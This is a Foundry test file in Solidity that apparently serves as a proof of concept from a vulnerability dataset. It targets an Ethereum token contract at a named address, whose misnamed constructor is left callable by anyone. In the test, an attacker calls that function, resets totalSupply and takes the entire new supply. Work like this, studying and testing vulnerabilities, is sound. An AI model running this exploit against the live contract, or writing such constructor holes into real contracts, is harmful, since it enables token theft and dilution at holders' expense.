// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x9ef0eb9d97e4e7c8612d4e5aaf9201e35bd3670b
// Bug: Misnamed constructor: EAI_TokenERC20(...) is a plain public function of EAI_TokenERC, so anyone can reset totalSupply and credit it to msg.sender.
// Test: attacker calls EAI_TokenERC20(1e6,"x","y") and holds the whole new totalSupply.
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract EAI_TokenERC_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("EAI_TokenERC.sol:EAI_TokenERC");

    }

    function test_EAI_TokenERC20_attackerMintsSupply() public {
        assertEq(_u(abi.encodeWithSignature("balanceOf(address)", attacker)), 0);
        (bool ok,) = _call(attacker, abi.encodeWithSignature("EAI_TokenERC20(uint256,string,string)", uint256(1000000), "x", "y"));
        assertTrue(ok);
        uint256 ts = _u(abi.encodeWithSignature("totalSupply()"));
        assertGt(ts, 0);
        assertEq(_u(abi.encodeWithSignature("balanceOf(address)", attacker)), ts);
    }
}
